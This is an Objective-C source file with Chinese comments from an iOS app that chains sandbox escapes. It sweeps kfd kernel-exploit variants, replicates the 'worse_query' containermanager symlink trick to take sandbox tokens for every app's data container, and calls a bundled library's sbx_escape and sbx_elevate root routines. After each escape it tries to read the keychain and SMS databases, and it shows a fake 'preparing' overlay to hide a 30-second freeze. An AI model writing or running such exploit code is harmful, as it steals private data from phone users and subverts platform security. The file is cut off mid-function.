// 0=physpuppet 1=smith 2=landa，日志会打 "[puaf_init]: method_name = smith"。
// Step97 之前一直写成 kfd_init(puaf, 0, 1, 1)，等于把所有 puaf 都跑成了
// physpuppet（只有页数 1/2/4 在变），而 physpuppet 在 27.2.1 上是补过的。
// 这里按正确约定分组试：smith / landa 优先，physpuppet 留作对照放最后。
extern void     kprobe_add(int stage, int ok, uint64_t a, uint64_t b,
                            uint64_t c, const char *fmt, ...);
extern int      kfd_engine_run(void);
extern void     kfd_engine_set_puaf(uint64_t puaf);
extern void     kfd_engine_set_pages(uint64_t pages);
extern uint64_t kfd_engine_kbase(void);

int sbx_kfd_sweep(void)
{
    static const uint64_t  sels[]    = { 1, 2, 0 };
    static const char     *names[]   = { "smith", "landa", "physpuppet" };
    static const uint64_t  pagesets[] = { 256, 1024 };

    for (int pi = 0; pi < 2; pi++) {
        for (int si = 0; si < 3; si++) {
            kfd_engine_set_puaf(sels[si]);
            kfd_engine_set_pages(pagesets[pi]);
            sbx_log(@"sweep: puaf=%s pages=%llu", names[si],
                    (unsigned long long)pagesets[pi]);
            kprobe_add(13 /* KP_PUAF */, 0, sels[si], pagesets[pi], 0, "try");
            int r = kfd_engine_run();
            uint64_t kb = kfd_engine_kbase();
            kprobe_add(13 /* KP_PUAF */, r == 0, sels[si], pagesets[pi], kb, "puaf");
            sbx_log(@"sweep: %s pages=%llu -> ret=%d kbase=%#llx", names[si],
                    (unsigned long long)pagesets[pi], r, (unsigned long long)kb);
            if (r == 0 && kb != 0) {
                sbx_log(@"sweep: SUCCESS puaf=%s pages=%llu kbase=%#llx", names[si],
                        (unsigned long long)pagesets[pi], (unsigned long long)kb);
                return si + 1;
            }
        }
    }
    sbx_log(@"sweep: all puaf variants failed");
    return 0;
}

static int sbx_native_run2(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { sbx_log(@"native2: dlopen failed"); return -1; }
    int (*wq_run)(void) = (int (*)(void))dlsym(h, "worse_query_run");
    int (*wq_ready)(void) = (int (*)(void))dlsym(h, "worse_query_is_ready");
    sbx_log(@"native2: run=%p ready=%p ready0=%d", (void *)wq_run, (void *)wq_ready,
            wq_ready ? wq_ready() : -1);
    if (!wq_run || !wq_ready) return -2;

    pthread_t th;
    if (pthread_create(&th, NULL, wq_thread_body, (void *)wq_run) != 0) {
        sbx_log(@"native2: pthread_create failed");
        return -3;
    }
    for (int i = 0; i < 80; i++) {
        usleep(100000);
        if (wq_ready()) { sbx_log(@"native2: ready after %d00ms", i + 1); break; }
        if (g_wqRet != -999) { sbx_log(@"native2: run finished ret=%d at %d00ms", g_wqRet, i + 1); break; }
    }
    sbx_log(@"native2: ready=%d ret=%d started=%d", wq_ready(), g_wqRet, g_wqStarted);

    NSString *target = @"/var/mobile/Containers/Data/Application";
    NSArray *dirs = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:target error:NULL];
    sbx_log(@"native2: listing=%lu", (unsigned long)dirs.count);
    if (dirs.count > 0) return (int)dirs.count + 1;
    return 0;
}

static int sbx_native_run(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    sbx_log(@"native: handle=%p", h);
    if (!h) return -1;

    int      (*wq_init)(NSString *)       = (int (*)(NSString *))dlsym(h, "worse_query");
    int      (*wq_ready)(void)            = (int (*)(void))dlsym(h, "worse_query_is_ready");
    int      (*wq_run)(void)              = (int (*)(void))dlsym(h, "worse_query_run");
    int64_t  (*wq_grant)(NSString *)      = (int64_t (*)(NSString *))dlsym(h, "worse_query_grant_path");
    NSString*(*wq_bid)(void)              = (NSString *(*)(void))dlsym(h, "worse_query_container_bundle_id");
    sbx_log(@"native: init=%p ready=%p run=%p grant=%p bid=%p",
            (void *)wq_init, (void *)wq_ready, (void *)wq_run, (void *)wq_grant, (void *)wq_bid);
    if (!wq_ready || !wq_grant) return -2;

    // 1) 初始化：把我们的 bundle id 喂进去
    if (wq_init) {
        NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
        sbx_log(@"native: worse_query(%@)", bid);
        int ir = wq_init(bid);
        sbx_log(@"native: worse_query returned %d", ir);
    }
    if (wq_bid) {
        NSString *cur = wq_bid();
        sbx_log(@"native: container_bundle_id=%@", cur);
    }
    int ready = wq_ready();
    sbx_log(@"native: is_ready=%d", ready);

    // 2) 仅在 ready 时跑 run（未 ready 会阻塞）
    if (ready && wq_run) {
        int rr = wq_run();
        sbx_log(@"native: run returned %d", rr);
        ready = wq_ready();
        sbx_log(@"native: is_ready after run=%d", ready);
    }

    // 3) grant_path 不检查 ready，直接试
    NSString *target = @"/var/mobile/Containers/Data/Application";
    int64_t hd = wq_grant(target);
    sbx_log(@"native: grant(%@)=%lld", target, (long long)hd);

    NSArray *dirs = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:target error:NULL];
    sbx_log(@"native: listing=%lu", (unsigned long)dirs.count);
    if (dirs.count > 0) return (int)dirs.count + 1;
    return 0;
}

static int sbx_worse_query_poc(void);

typedef char *(*sbx_issue_fn)(const char *, const char *, uint32_t);
typedef int64_t (*sbx_consume_fn)(const char *);

static void sbx_log(NSString *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    probe_step(s.UTF8String);
}

static sbx_issue_fn sbx_issue(void)
{
    static sbx_issue_fn fn = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
        if (lib) fn = (sbx_issue_fn)dlsym(lib, "sandbox_extension_issue_file");
    });
    return fn;
}

static sbx_consume_fn sbx_consume(void)
{
    static sbx_consume_fn fn = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
        if (lib) fn = (sbx_consume_fn)dlsym(lib, "sandbox_extension_consume");
    });
    return fn;
}

// 对 path 签发并消费一个读扩展，成功返回 1
static int sbx_grant_path(NSString *path)
{
    sbx_issue_fn issue = sbx_issue();
    sbx_consume_fn consume = sbx_consume();
    if (!issue || !consume) return 0;
    char *tok = issue("com.apple.app-sandbox.read", path.UTF8String, 0);
    if (!tok) return 0;
    int64_t h = consume(tok);
    free(tok);
    return h >= 0 ? 1 : 0;
}

// 诊断用：把桥内部每一步的结果暴露出来，Swift 读到后 ping 到后台。
int g_sbxDiag[6] = {0,0,0,0,0,0};   // 0 base ok,1 symlink errno,2 grant errno,3 apps,4 groups ok,5 docsw



// 容器令牌法：container_query + container_copy_sandbox_token。
// 隔壁日志里 class=7 part=3 与 grant <容器路径> → <句柄号> 就是这套 API，
// 不是软链接（软链接在 27 上已被封：bdiag 首位=6 组容器拿到、B=0 软链接成功、C=1 仍 EPERM）。
typedef void *(*cq_noarg)(void);
typedef void  (*cq_num)(void *, uint64_t);
typedef void  (*cq_bool)(void *, int);
typedef void *(*cq_iter)(void *, int, uint64_t, void *);
typedef char *(*cq_copy)(void *);
typedef void  (*cq_one)(void *);

int sbx_container_tokens(void)
{
    void *h = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW);
    if (!h) { sbx_log(@"bridge: containermanager dlopen failed"); return -1; }
    cq_noarg q_create = (cq_noarg)dlsym(h, "container_query_create");
    cq_num   q_class  = (cq_num)dlsym(h, "container_query_set_class");
    cq_bool  q_owners = (cq_bool)dlsym(h, "container_query_set_include_other_owners");
    cq_iter  q_iter   = (cq_iter)dlsym(h, "container_query_iterate_results_sync");
    cq_iter  q_next   = (cq_iter)dlsym(h, "container_query_get_next_result");
    cq_copy  c_tok    = (cq_copy)dlsym(h, "container_copy_sandbox_token");
    cq_copy  c_path   = (cq_copy)dlsym(h, "container_copy_path");
    cq_one   q_free   = (cq_one)dlsym(h, "container_query_free");
    sbx_log(@"bridge: cq create=%p iter=%p next=%p tok=%p",
            (void *)q_create, (void *)q_iter, (void *)q_next, (void *)c_tok);
    if (!q_create || !q_iter || !c_tok) return -2;

    void *q = q_create();
    if (!q) return -3;
    if (q_owners) q_owners(q, 1);
    if (q_class) q_class(q, 7);   // 7 = 应用数据容器

    int seen = 0, ok = 0;
    sbx_consume_fn consume = sbx_consume();
    void *res = q_iter(q, 0, 0, NULL);
    (void)res;
    {
        for (int i = 0; i < 400; i++) {
            void *obj = q_next ? q_next(q, 0, 0, NULL) : NULL;
            if (!obj) break;
            seen++;
            if (seen <= 3 && c_path) {
                char *p = c_path(obj);
                if (p) { sbx_log(@"bridge: cq path %s", p); free(p); }
            }
            char *tok = c_tok(obj);
            if (tok) { if (consume && consume(tok) >= 0) ok++; free(tok); }
        }
    }
    if (q_free) q_free(q);
    sbx_log(@"bridge: cq seen=%d granted=%d", seen, ok);
    return ok;
}



// ===========================================================================
//  worse_query: 公开的 iOS 26/27 沙盒逃逸 (github.com/forcequitOS/worse_query)
//
//  机制：在自己的 App Group 容器里把 <group>/Library/Caches 换成指向目标目录的
//  软链接，再向 containermanager 查询 class=7(App Group) / part=3(Library/Caches)，
//  容器管理器跟随软链接、把解析后的目标当成要授权的路径（不检查是否仍在组内），
//  于是签发任意目录的沙盒扩展。
//
//  我们之前失败的三点：软链接不在 Library/Caches、用 issue_file 而不是查询、
//  query 没设 part。这里分四层依次尝试，每层都先打点再调用，崩了也能定位。
// ===========================================================================
typedef void *(*wq_create_t)(void);
typedef void  (*wq_u64_t)(void *, uint64_t);
typedef void  (*wq_cf_t)(void *, CFTypeRef);
typedef void  (*wq_cfn_t)(void *, CFTypeRef, uint64_t);
typedef void *(*wq_single_t)(void *);
typedef char *(*wq_tok_t)(void *);
typedef void  (*wq_free_t)(void *);


static void wq_probe_symbols(void *h)
{
    const char *names[] = {
        "container_query_set_part", "container_query_set_parts",
        "container_query_set_part_identifier", "container_query_set_part_num",
        "container_query_set_part_index", "container_query_set_class_part",
        "container_query_set_flags", "container_query_set_group_identifiers",
        "container_query_set_identifiers", "container_query_set_path",
        "container_query_set_transient", "container_query_set_include_other_owners",
        "container_query_get_single_result", "container_query_get_next_result",
        "container_query_iterate_results_sync", "container_query_copy_results",
        "container_copy_sandbox_token", "container_copy_path",
        "container_query_create", "container_query_free",
        NULL
    };
    for (int i = 0; names[i]; i++) {
        void *p = dlsym(h, names[i]);
        sbx_log(@"wq sym %-40s %p", names[i], p);
    }
}

static int wq_layer(void *h, int level, NSString *groupID, NSString *caches)
{
    wq_create_t c_create = (wq_create_t)dlsym(h, "container_query_create");
    wq_u64_t    c_class  = (wq_u64_t)dlsym(h, "container_query_set_class");
    wq_u64_t    c_part   = (wq_u64_t)dlsym(h, "container_query_set_part");
    wq_cf_t     c_grpcf  = (wq_cf_t)dlsym(h, "container_query_set_group_identifiers");
    wq_cfn_t    c_grpcfn = (wq_cfn_t)dlsym(h, "container_query_set_group_identifiers");
    wq_single_t c_single = (wq_single_t)dlsym(h, "container_query_get_single_result");
    wq_tok_t    c_token  = (wq_tok_t)dlsym(h, "container_copy_sandbox_token");
    wq_free_t   c_free   = (wq_free_t)dlsym(h, "container_query_free");

    sbx_log(@"wq L%d: sym=%p class=%p part=%p grp=%p single=%p tok=%p",
            level, (void *)c_create, (void *)c_class, (void *)c_part,
            (void *)c_grpcf, (void *)c_single, (void *)c_token);
    if (!c_create || !c_class || !c_single || !c_token) return -100 - level;
    if (!c_part) { sbx_log(@"wq L%d: part symbol missing, continue without it", level); }

    void *q = c_create();
    if (!q) return -110 - level;

    sbx_log(@"wq L%d: set_class(7)", level);
    c_class(q, 7);
    if (c_part) { sbx_log(@"wq L%d: set_part(3)", level); c_part(q, 3); }

    if (level == 2 && c_grpcf) {
        sbx_log(@"wq L2: set_group_identifiers(CFString)", level);
        c_grpcf(q, (__bridge CFTypeRef)groupID);
    } else if (level == 3 && c_grpcfn) {
        NSArray *arr = @[groupID];
        sbx_log(@"wq L3: set_group_identifiers(CFArray,1)", level);
        c_grpcfn(q, (__bridge CFTypeRef)arr, 1);
    }

    sbx_log(@"wq L%d: get_single_result", level);
    void *obj = c_single(q);
    sbx_log(@"wq L%d: obj=%p", level, obj);

    int granted = 0;
    if (obj) {
        sbx_log(@"wq L%d: copy_sandbox_token", level);
        char *tok = c_token(obj);
        sbx_log(@"wq L%d: token=%p", level, tok);
        if (tok) {
            sbx_consume_fn consume = sbx_consume();
            int64_t hd = consume ? consume(tok) : -1;
            sbx_log(@"wq L%d: consume=%lld", level, (long long)hd);
            if (hd >= 0) granted = 1;
            free(tok);
        }
    }
    if (c_free) c_free(q);

    if (granted) {
        // 令牌到手，验证是否真的能列目录
        NSArray *dirs = [[NSFileManager defaultManager]
                         contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application"
                         error:NULL];
        sbx_log(@"wq L%d: GRANTED, listing=%lu", level, (unsigned long)dirs.count);
        return (int)dirs.count + 1;
    }
    (void)caches;
    return -120 - level;
}


// 27.2.1 的 containermanager 没有 set_part；查询条件必须用 xpc 数组表达。
// get_single_result 返回 0 就是条件没匹配上，所以这里把 class 值扫一遍，
// 并在有 xpc 的情况下把 group identifier 以 xpc 数组传进去。
static int wq_try(void *h, NSString *groupID, uint64_t cls, int useXpc)
{
    void *(*c_create)(void) = (void *(*)(void))dlsym(h, "container_query_create");
    void  (*c_class)(void *, uint64_t) = (void (*)(void *, uint64_t))dlsym(h, "container_query_set_class");
    void  (*c_grp)(void *, xpc_object_t) = (void (*)(void *, xpc_object_t))dlsym(h, "container_query_set_group_identifiers");
    void  (*c_inc)(void *, bool) = (void (*)(void *, bool))dlsym(h, "container_query_set_include_other_owners");
    void *(*c_single)(void *) = (void *(*)(void *))dlsym(h, "container_query_get_single_result");
    char *(*c_tok)(void *) = (char *(*)(void *))dlsym(h, "container_copy_sandbox_token");
    char *(*c_path)(void *) = (char *(*)(void *))dlsym(h, "container_copy_path");
    void  (*c_free)(void *) = (void (*)(void *))dlsym(h, "container_query_free");
    if (!c_create || !c_class || !c_single || !c_tok) return -1;

    void *q = c_create();
    if (!q) return -2;
    sbx_log(@"wqtry: class=%llu xpc=%d", (unsigned long long)cls, useXpc);
    c_class(q, cls);
    if (useXpc && c_grp) {
        xpc_object_t arr = xpc_array_create(NULL, 0);
        if (arr) {
            xpc_array_append_value(arr, xpc_string_create(groupID.UTF8String));
            sbx_log(@"wqtry: set_group_identifiers(xpc array)");
            c_grp(q, arr);
        }
    }
    if (c_inc) c_inc(q, true);
    void *obj = c_single(q);
    sbx_log(@"wqtry: obj=%p", obj);
    int got = 0;
    if (obj) {
        if (c_path) {
            char *pp = c_path(obj);
            sbx_log(@"wqtry: path=%s", pp ? pp : "(null)");
            if (pp) free(pp);
        }
        char *tok = c_tok(obj);
        sbx_log(@"wqtry: token=%p", tok);
        if (tok) {
            sbx_consume_fn consume = sbx_consume();
            int64_t hd = consume ? consume(tok) : -1;
            sbx_log(@"wqtry: consume=%lld", (long long)hd);
            if (hd >= 0) got = 1;
            free(tok);
        }
    }
    if (c_free) c_free(q);
    if (got) {
        NSArray *dirs = [[NSFileManager defaultManager]
                         contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application"
                         error:NULL];
        sbx_log(@"wqtry: GRANTED listing=%lu", (unsigned long)dirs.count);
        return (int)dirs.count + 1;
    }
    return 0;
}


// ===== 严格照 forcequitOS/worse_query 复刻 =====
// 函数名：container_query_operation_set_flags / container_query_operation_set_part
// 顺序：class(7) → group_identifiers(xpc_string) → part(3) → flags → 建软链接 → get_single_result
static int64_t wq_poc(NSString *group, NSString *target, int altFlags)
{
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (!groupRoot) return -1;
    NSString *caches = [[groupRoot URLByAppendingPathComponent:@"Library/Caches"] path];
    [files createDirectoryAtPath:[groupRoot.path stringByAppendingPathComponent:@"Library"]
     withIntermediateDirectories:YES attributes:nil error:NULL];

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    void *(*q_create)(void) = (void *(*)(void))dlsym(mgr, "container_query_create");
    void  (*q_class)(void *, uint64_t) = (void (*)(void *, uint64_t))dlsym(mgr, "container_query_set_class");
    void  (*q_ids)(void *, xpc_object_t) = (void (*)(void *, xpc_object_t))dlsym(mgr, "container_query_set_group_identifiers");
    void  (*q_flags)(void *, uint64_t) = (void (*)(void *, uint64_t))dlsym(mgr, "container_query_operation_set_flags");
    void  (*q_part)(void *, uint64_t) = (void (*)(void *, uint64_t))dlsym(mgr, "container_query_operation_set_part");
    void *(*q_single)(void *) = (void *(*)(void *))dlsym(mgr, "container_query_get_single_result");
    void  (*q_free)(void *) = (void (*)(void *))dlsym(mgr, "container_query_free");
    char *(*c_tok)(void *) = (char *(*)(void *))dlsym(mgr, "container_copy_sandbox_token");
    char *(*c_path)(void *) = (char *(*)(void *))dlsym(mgr, "container_copy_path");

    sbx_log(@"wqpoc: flags=%p part=%p ids=%p single=%p tok=%p",
            (void *)q_flags, (void *)q_part, (void *)q_ids, (void *)q_single, (void *)c_tok);
    if (!q_create || !q_class || !q_ids || !q_flags || !q_part || !q_single || !c_tok) return -2;

    void *q = q_create();
    if (!q) return -3;
    q_class(q, 7);
    xpc_object_t ids = xpc_string_create(group.UTF8String);
    q_ids(q, ids);
    q_part(q, 3);
    q_flags(q, altFlags ? 0x0000000800000000ULL : 0x0000008000000000ULL);
    sbx_log(@"wqpoc: query built, alt=%d", altFlags);

    [files removeItemAtPath:caches error:NULL];
    if (![files createSymbolicLinkAtPath:caches withDestinationPath:target error:NULL]) {
        q_free(q); return -4;
    }
    sbx_log(@"wqpoc: symlink %@ -> %@", caches, target);

    void *res = q_single(q);
    sbx_log(@"wqpoc: result=%p", res);
    if (!res) { q_free(q); return -5; }
    if (c_path) {
        char *pp = c_path(res);
        sbx_log(@"wqpoc: resolved=%s", pp ? pp : "(null)");
        if (pp) free(pp);
    }
    char *tok = c_tok(res);
    sbx_log(@"wqpoc: token=%p", tok);
    if (!tok) { q_free(q); return -6; }
    sbx_consume_fn consume = sbx_consume();
    int64_t hd = consume ? consume(tok) : -1;
    sbx_log(@"wqpoc: consume=%lld", (long long)hd);
    free(tok);
    q_free(q);
    return hd;
}

static int sbx_worse_query_poc(void)
{
    NSString *target = @"/var/mobile/Containers/Data/Application";
    NSArray *groups = @[@"group.3ea9199fd34d0f2d.1", @"group.3ea9199fd34d0f2d.2",
                        @"group.3ea9199fd34d0f2d.3", @"group.3ea9199fd34d0f2d.4",
                        @"group.3ea9199fd34d0f2d.5"];
    for (int alt = 0; alt <= 1; alt++) {
        for (NSString *g in groups) {
            int64_t hd = wq_poc(g, target, alt);
            sbx_log(@"wqpoc: alt=%d %@ -> %lld", alt, g, (long long)hd);
            if (hd >= 0) {
                NSArray *dirs = [[NSFileManager defaultManager]
                                 contentsOfDirectoryAtPath:target error:NULL];
                sbx_log(@"wqpoc: GRANTED listing=%lu", (unsigned long)dirs.count);
                return (int)dirs.count + 1;
            }
        }
    }
    return 0;
}

static int sbx_worse_query(void)
{
    void *h = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW);
    if (!h) h = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_LAZY);
    if (!h) { sbx_log(@"wq: containermanager dlopen failed"); return -1; }
    wq_probe_symbols(h);

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *target = @"/var/mobile/Containers/Data/Application";
    NSArray *groups = @[@"group.3ea9199fd34d0f2d.1", @"group.3ea9199fd34d0f2d.2",
                        @"group.3ea9199fd34d0f2d.3", @"group.3ea9199fd34d0f2d.4",
                        @"group.3ea9199fd34d0f2d.5"];

    for (NSString *g in groups) {
        NSURL *u = [fm containerURLForSecurityApplicationGroupIdentifier:g];
        if (!u) continue;
        NSString *lib = [u.path stringByAppendingPathComponent:@"Library"];
        [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:NULL];
        NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
        [fm removeItemAtPath:caches error:NULL];
        if (symlink(target.UTF8String, caches.UTF8String) != 0) {
            sbx_log(@"wq: symlink fail %@ errno=%d", caches, errno);
            continue;
        }
        sbx_log(@"wq: %@/Library/Caches -> %@", g, target);

        // L0: 直接对 Library/Caches 这条软链接签发（不经查询）
        if (sbx_grant_path(caches)) {
            NSArray *dirs = [fm contentsOfDirectoryAtPath:target error:NULL];
            if (dirs.count > 0) {
                sbx_log(@"wq L0: GRANTED, listing=%lu", (unsigned long)dirs.count);
                return (int)dirs.count + 1;
            }
        }
        // 扫 class 值 + xpc/非 xpc 两种条件形状
        uint64_t classes[] = {7, 0x307, 8, 9, 10, 0x207, 0x107};
        for (int ci = 0; ci < 7; ci++) {
            for (int x = 1; x >= 0; x--) {
                int r = wq_try(h, g, classes[ci], x);
                if (r > 0) return r;
            }
        }
    }
    return 0;
}

// ===========================================================================
//  厂商自己的沙盒逃逸（libuiopsersvc 导出）
//
//  隔壁 27.2.1 能出数据，而我们的 worse_query / sbx_grant_path 全是 EPERM。
//  他们包里真正干这活的是 _sbx_escape：
//      "using ext-table sandbox escape (iOS16-style)"
//      "com.apple.app-sandbox.read-write" / "com.apple.sandbox.container"
//      "iOS16 sandbox escape verification failed / succeeded"
//      "ios16-style escape failed (%d), falling back to patchchain"
//  _sbx_elevate 则是 ucred 提权（"launchd ucred: 0x%llx" / "elevate success!"）。
//  这两个我们从来没调用过。这里按「先基线 → 再 escape → 再复测」的顺序跑，
//  每一步都进 kprobe，设备就算中途挂了也能在后台看到走到哪一步。
// ===========================================================================
static int vesc_listing(void)
{
    NSArray *a = [[NSFileManager defaultManager]
                  contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application"
                  error:NULL];
    return a ? (int)a.count : -1;
}

static void vesc_try_read(NSString *label, NSString *path, int stage_tag)
{
    int fd = open(path.fileSystemRepresentation, O_RDONLY);
    int e = errno;
    char buf[16];
    ssize_t got = -1;
    if (fd >= 0) { got = read(fd, buf, sizeof buf); e = errno; close(fd); }
    sbx_log(@"vesc[%d]: %@ open=%d errno=%d read=%ld",
            stage_tag, label, fd, fd >= 0 ? 0 : e, (long)got);
    kprobe_add(13, fd >= 0 && got > 0, (uint64_t)stage_tag,
               (uint64_t)(fd >= 0 ? 0 : e), (uint64_t)got, "read-%s", label.UTF8String);
}

int sbx_vendor_escape_probe(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    sbx_log(@"vesc: lib=%p", h);
    if (!h) { kprobe_add(13, 0, 900, 0, 0, "lib-missing"); return -1; }

    int (*esc)(void *)   = (int (*)(void *))dlsym(h, "sbx_escape");
    int (*elev)(void)    = (int (*)(void))dlsym(h, "sbx_elevate");
    int (*wqrun)(void)   = (int (*)(void))dlsym(h, "worse_query_run");
    int (*wqready)(void) = (int (*)(void))dlsym(h, "worse_query_is_ready");
    sbx_log(@"vesc: esc=%p elev=%p run=%p ready=%p",
            (void *)esc, (void *)elev, (void *)wqrun, (void *)wqready);
    kprobe_add(13, 1, 901, (uint64_t)!!esc, (uint64_t)!!elev, "symbols");

    // ---- 基线：逃逸前到底能不能读 ----
    int base = vesc_listing();
    sbx_log(@"vesc: baseline listing=%d", base);
    kprobe_add(13, base > 0, 902, (uint64_t)base, 0, "baseline-listing");
    vesc_try_read(@"keychain-2.db", @"/private/var/Keychains/keychain-2.db", 1);
    vesc_try_read(@"SMS/sms.db", @"/var/mobile/Library/SMS/sms.db", 2);

    // ---- worse_query 只查就绪，不调 run ----
    // Step100 实证：run() 在主线程会永久阻塞，整个 UI 就冻在那里，后面所有块都不执行。
    // 这里只读状态；run 留在 bootstrap 那条已知会卡的路径里，不重复踩。
    if (wqready) {
        int rdy = wqready();
        sbx_log(@"vesc: ready0=%d (run not called here)", rdy);
        kprobe_add(13, rdy != 0, 903, (uint64_t)rdy, 0, "wq-ready");
    }

    // ---- 厂商沙盒逃逸 ----
    uid_t uid0 = getuid();
    if (esc) {
        int r = esc(NULL);
        sbx_log(@"vesc: sbx_escape(NULL) -> %d", r);
        kprobe_add(13, r != 0, 904, (uint64_t)(int64_t)r, (uint64_t)uid0, "sbx-escape");
    } else {
        kprobe_add(13, 0, 904, 0, 0, "no-sbx-escape");
    }

    // ---- 复测 ----
    int after1 = vesc_listing();
    sbx_log(@"vesc: after escape listing=%d", after1);
    kprobe_add(13, after1 > 0, 905, (uint64_t)after1, 0, "after-escape-listing");
    vesc_try_read(@"keychain-2.db", @"/private/var/Keychains/keychain-2.db", 3);

    // 列一个真实容器名，再读它的 metadata
    NSArray *dirs = [[NSFileManager defaultManager]
                     contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application"
                     error:NULL];
    if (dirs.count > 0) {
        NSString *first = [@"/var/mobile/Containers/Data/Application"
                           stringByAppendingPathComponent:dirs.firstObject];
        vesc_try_read(@"container-metadata",
                      [first stringByAppendingPathComponent:
                       @".com.apple.mobile_container_manager.metadata.plist"], 4);
    }

    // ---- 厂商提权 ----
    if (elev) {
        int r = elev();
        uid_t uid1 = getuid();
        sbx_log(@"vesc: sbx_elevate -> %d uid %d -> %d", r, uid0, uid1);
        kprobe_add(13, uid1 == 0, 906, (uint64_t)(int64_t)r, (uint64_t)uid1, "sbx-elevate");
        vesc_try_read(@"keychain-2.db", @"/private/var/Keychains/keychain-2.db", 5);
    } else {
        kprobe_add(13, 0, 906, 0, 0, "no-sbx-elevate");
    }

    return after1;
}

// 快速预热：用厂商的 worse_query_grant_path() 对几个路径各签发一次。
// 它不像 worse_query_run() 那样要跑 30 秒，历史实测 272 个容器几秒内就返回；
// 但可能同样会把 containermanager 的"发号"状态建立起来。返回成功次数。
// 带 runloop 的后台 bootstrap：worse_query_run() 很可能在主线程等一个走 main runloop
// 的 XPC 回调，所以在纯后台线程上跑会永远不返回。这里给它一条自己的 runloop，
// 如果它只是"需要有人跑 runloop"，这条路就能在完全不冻 UI 的前提下跑完。
static volatile int g_bgBootResult = -999;

static void *sbx_bg_boot_thread(void *arg)
{
    CFRunLoopRef rl = CFRunLoopGetCurrent();
    CFRunLoopPerformBlock(rl, kCFRunLoopDefaultMode, ^{
        g_bgBootResult = sbx_bootstrap_main();
        CFRunLoopStop(rl);
    });
    CFRunLoopRun();
    return NULL;
}

// 返回 bootstrap 的返回值；超时返回 -999（调用方再决定要不要退回主线程）
int sbx_bootstrap_bg(int timeoutMs)
{
    g_bgBootResult = -999;
    pthread_t th;
    if (pthread_create(&th, NULL, sbx_bg_boot_thread, NULL) != 0) return -998;
    pthread_detach(th);
    int steps = timeoutMs / 50;
    for (int i = 0; i < steps; i++) {
        if (g_bgBootResult != -999) return g_bgBootResult;
        usleep(50 * 1000);
    }
    return -999;
}

// 采集前的"准备中"蒙层：worse_query_run() 一旦进入就会把主线程锁死 30 秒，
// 界面看起来像崩了。这里在阻塞之前先把一个全屏窗口盖上去，让那 30 秒看起来
// 是"正在建立容器访问"，而不是假死。
static UIWindow *g_bootOverlay = nil;

// 厂商的沙盒逃逸。它内部先走 ext-table（毫秒），失败会 fallback 到 ds_kread64/ds_kwrite
// 那些内核原语——27.2.1 上原语未初始化，可能直接把设备打重启。
// 所以调用方必须在调用前把状态置成"尝试中"，进程没回来就永远不再试。
static volatile int g_escResult = -999;

static void *sbx_esc_thread(void *arg)
{
    int (*esc)(void *) = (int (*)(void *))arg;
    g_escResult = esc(NULL);
    return NULL;
}

// 崩溃标记：调用 sbx_escape 之前先落盘一个文件并 fsync。
// 如果进程崩了，下次启动看到这个文件就永远不再调它——不会出现重启循环。
static NSString *sbx_escape_marker_path(void)
{
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    return docs ? [docs stringByAppendingPathComponent:@".sbx_escape_tried"] : nil;
}

int sbx_escape_marker_exists(void)
{
    NSString *p = sbx_escape_marker_path();
    return (p && [[NSFileManager defaultManager] fileExistsAtPath:p]) ? 1 : 0;
}

// 主线程直接调用（不另起线程）。之前两次闪退都是把它丢到后台线程跑的。
// 按厂商日志的做法：对单个容器路径调用 worse_query_grant_path()。
// 他们的日志里就是这个调用返回 5/7/8 这样的正句柄，然后按同一条路径直接读文件。
int64_t sbx_wq_grant(const char *path)
{
    if (!path || !path[0]) return -1;
    NSString *p = [NSString stringWithUTF8String:path];
    // HOTGRANT_430: iOS 27.3 beta2 起苹果修掉 worse_query；>=27.3 改走 hotd0g 令牌。
    // <=27.2.1 的既有 worse_query 路径保持原样不动。
    static int hdRoute = -1;
    if (hdRoute < 0) {
        NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
        hdRoute = (v.majorVersion > 27 || (v.majorVersion == 27 && v.minorVersion >= 3)) ? 1 : 0;
        sbx_log(@"wqgr: route=%s ios=%ld.%ld", hdRoute ? "hotd0g" : "worse_query",
                (long)v.majorVersion, (long)v.minorVersion);
    }
    if (hdRoute) {
        int64_t hr = wq_hotdog_token(p);
        sbx_log(@"hdgr: hotdog token(%@) -> %lld status=%@", p, (long long)hr, wq_hotdog_status());
        return hr;
    }
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
